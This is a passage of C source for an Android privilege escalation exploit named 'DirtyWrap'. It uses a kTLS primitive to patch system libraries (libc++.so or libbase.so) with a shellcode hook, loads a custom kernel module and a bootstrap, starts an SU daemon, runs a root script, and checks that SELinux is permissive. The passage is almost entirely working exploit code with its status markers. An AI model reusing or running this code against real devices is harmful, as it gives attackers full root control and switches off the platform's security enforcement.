        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        /* The crash_dump bridge does the actual open/read from its domain;
         * keep upstream's F_OK probe and its three candidates. */
        if (access(candidates[i], F_OK) == 0)
            return candidates[i];
    }
    return NULL;
}

static int setup(void) {
    if (preflight_paths() != 0) return 2;
    long ps = sysconf(_SC_PAGESIZE);
    if (ps != 4096) {
        printf("preflight: unsupported page size %ld (this chain currently requires 4K)\n", ps);
        return 2;
    }
    g_page_size = (size_t)ps;
    {
        /* All kernel-side markers are shared flat /dev files. Give each run
         * a unique tag (pid alone can repeat after a reboot) so stale
         * /dev/df*, /dev/dwdone* and /dev/dwfail* files cannot mask this run. */
        static const char hex[] = "0123456789abcdef";
        unsigned int v = (unsigned int)getpid() * 2654435761u;
        int r = open("/dev/urandom", O_RDONLY | O_CLOEXEC);
        if (r >= 0) {
            unsigned int rnd = 0;
            if (read(r, &rnd, sizeof(rnd)) == (ssize_t)sizeof(rnd)) v ^= rnd;
            close(r);
        }
        for (int i = 0; i < 8; i++) g_run_tag[i] = hex[(v >> ((7 - i) * 4)) & 0xf];
        g_run_tag[8] = '\0';
    }

    const char *ko_target = detect_ko_target();
    if (!ko_target) {
        printf("ERROR: no candidate vendor .so found for the module image "
               "(need an existing vendor candidate)\n");
        return 2;
    }
    libcxx_ko_target = libcxx_data + libcxx_ko_target_off;
    strncpy(libcxx_ko_target, ko_target, 63);
    libcxx_ko_target[63] = '\0';

    /* per-run mutex path: the previous run's /dev/df would otherwise
     * permanently block the shellcode (O_EXCL) until reboot. */
    char *mutex_path = libcxx_data + libcxx_mutex_off;
    snprintf(mutex_path, 16, "/dev/df%s", g_run_tag);
    if (access(mutex_path, F_OK) == 0)
        unlink(mutex_path); /* stale mutex from an old run/boot blocks O_EXCL */
    char *fail_marker = libcxx_data + libcxx_fail_off;
    snprintf(fail_marker, 32, "/dev/dwfail%s", g_run_tag);

    /* tell bootstrap which completion marker to create */
    char conf_path[160];
    snprintf(conf_path, sizeof(conf_path), "%s/dwroot.conf", g_stage);
    int cfd = open(conf_path, O_WRONLY | O_APPEND);
    if (cfd >= 0) {
        char line[64];
        int n = snprintf(line, sizeof(line), "run_id=%s\n", g_run_tag);
        if (n < 0 || n >= (int)sizeof(line) ||
            write(cfd, line, (size_t)n) != n) {
            close(cfd);
            printf("ERROR: cannot write run_id to %s\n", conf_path);
            return 2;
        }
        close(cfd);
    } else {
        printf("ERROR: cannot append run_id to %s: %s\n", conf_path, strerror(errno));
        return 2;
    }

    printf("=== setup ===\n");
    printf("found ko_target: %s\n", ko_target);
    printf("run tag: %s\n", g_run_tag);
    if (access("/system/bin/su", X_OK) != 0 && access("/data/adb/ksu", F_OK) != 0)
        printf("note: KernelSU/su not detected; ksud late-load will be skipped (non-fatal)\n");
    if (ktls_setup() != 0) {
        printf("ERROR: kTLS unavailable - device not vulnerable to DirtyWrap\n");
        return 2;
    }
    printf("kTLS attached (DirtyWrap primitive ready)\n");
    return 0;
}

static void dump_root_log(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return;
    printf("\n=== %s ===\n", path);
    char b[512];
    ssize_t n;
    while ((n = read(fd, b, sizeof(b))) > 0)
        fwrite(b, 1, (size_t)n, stdout);
    close(fd);
    printf("=== end ===\n");
}

static int exploit(void) {
    printf("\n=== exploit (patching files) ===\n");

    int rc = 3;
    int andr = 0, major = 0, minor = 0;
    if (read_device_versions(&andr, &major, &minor) != 0 ||
        !select_ko_image(andr, major, minor)) {
        printf("preflight: no exact KO image for this KMI; no files were patched\n");
        goto done;
    }
    size_t padded = ((size_t)libcxx_len + 15u) & ~(size_t)15u;
    uint64_t pre_hook, pre_shell;
    uint32_t pre_insn;
    if (find_hook_target("/system/lib64/libc++.so",
                         "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                         &pre_hook, &pre_shell, &pre_insn, padded) != 0 &&
        find_hook_target("/system/lib64/libbase.so",
                         "_ZN7android4base10LogMessageD1Ev",
                         &pre_hook, &pre_shell, &pre_insn, padded) != 0) {
        printf("preflight: no usable hook/code cave; no files were patched\n");
        goto done;
    }
    if (patch_helper()) goto done;
    if (patch_ko()) goto done;
    int hook_rc = patch_hook("/system/lib64/libc++.so",
                             "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    /* Target selection returns 1 before writing. libbase's logging destructor
     * also runs when init reaps an orphan, and may have more executable slack. */
    if (hook_rc == 1)
        hook_rc = patch_hook("/system/lib64/libbase.so",
                             "_ZN7android4base10LogMessageD1Ev",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    if (hook_rc) goto done;

    rc = 2;
    usleep(500000);

    printf("\n=== init  ===\n");
    createOrphanProcess();

    static const struct {
        const char *path;
        const char *msg;
        int         rc;
    } markers[] = {
        { "/dev/df",    "libc++: loading custom module",                    -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",               -1 },
        { "/dev/dfm1",  "bootstrap: loading config file",                   -1 },
        { "/dev/dfme0", "bootstrap: ERROR - reading config failed",          1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                    -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",     -1 },
        { "/dev/dfm3",  "bootstrap: setting partitions ro",                 -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed",    -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",                 -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",         1 },
        { "/dev/dfm5",  "bootstrap: starting SU daemon",                    -1 },
        { "/dev/sh_ok", "root-sh: shell exec works",                        -1 },
        { "/dev/rootsh_seen", "root.sh: found by bootstrap",                -1 },
        { "/dev/rootsh_ran", "root.sh: script body executed",               -1 },
        { "/dev/dfm6",  "ksud start: SUCCESS (optional; waiting for root completion)", -1 },
        { "/dev/dfme2", "ksud start: ERROR - ksud nonzero exit",             1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};
    /* ignore stale markers from previous runs */
    for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++)
        if (access(markers[j].path, F_OK) == 0) seen[j] = 1;

    char done_path[64], fail_path[64];
    snprintf(done_path, sizeof(done_path), "/dev/dwdone%s", g_run_tag);
    snprintf(fail_path, sizeof(fail_path), "/dev/dwfail%s", g_run_tag);

    for (int elapsed = 0; elapsed < 30000; elapsed += 10) {
        usleep(10000);
        if (access(done_path, F_OK) == 0) { rc = 0; goto done; }
        if (access(fail_path, F_OK) == 0) { rc = 1; goto done; }
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (!seen[j] && access(markers[j].path, F_OK) == 0) {
                seen[j] = 1;
                printf("%s\n", markers[j].msg);
                if (markers[j].rc >= 0) { rc = markers[j].rc; goto done; }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");
done:
    dump_root_log("/dev/dfblog");
    dump_root_log("/dev/sh_id");
    dump_root_log("/dev/rootsh.log");
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

static int sh_run(const char *cmd) {
    pid_t p = fork();
    if (p == 0) {
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    if (p < 0) return -1;
    int st;
    TEMP_FAILURE_RETRY(waitpid(p, &st, 0));
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && argv[1][0] == '/') g_stage = argv[1];
    int s = setup();
    if (s != 0) return s;
    int rc = exploit();
    if (cleanup() != 0 && rc == 0) rc = 4;
    if (rc == 0) {
        /* su is live now. Run the post-root hook as shell/app-domain root:
         * the umh/bootstrap domain (e.g. oplus_shell) cannot reach the
         * package service, but a normal shell domain can. */
        char sh_path[192];
        snprintf(sh_path, sizeof(sh_path), "%s/root.sh", g_stage);
        if (access("/system/bin/su", X_OK) == 0 && access(sh_path, F_OK) == 0) {
            printf("\n=== post-root hook ===\n");
            fflush(stdout);
            int h = -1;
            for (int i = 0; i < 8; i++) {
                char cmd[256];
                snprintf(cmd, sizeof(cmd), "/system/bin/su -c 'sh %s'", sh_path);
                h = sh_run(cmd);
                if (h == 0) break;
                usleep(1000000);   /* su may be ETXTBSY right after late-load */
            }
            printf("post-root hook exit=%d\n", h);
            dump_root_log("/dev/rootsh.log");
        }
        printf("\n=== verify ===\n");
        fflush(stdout);
        {
            /* Do not assume a su binary exists (device may have no KernelSU manager).
             * Report SELinux enforcement state directly instead. */
            int efd = open("/sys/fs/selinux/enforce", O_RDONLY);
            char eb[8] = {0};
            if (efd >= 0) {
                ssize_t en = read(efd, eb, sizeof(eb) - 1);
                close(efd);
                if (en > 0)
                    printf("selinux enforce=%s (%s)\n", eb[0] == '0' ? "0" : "1",
                           eb[0] == '0' ? "permissive" : "enforcing");
                if (en <= 0 || eb[0] != '0') {
                    printf("verify: SELinux is not permissive\n");
                    rc = 5;
                }
            } else {
                printf("selinux enforce: cannot read (%s)\n", strerror(errno));
                rc = 5;
            }
        }
    }
    return rc;
}
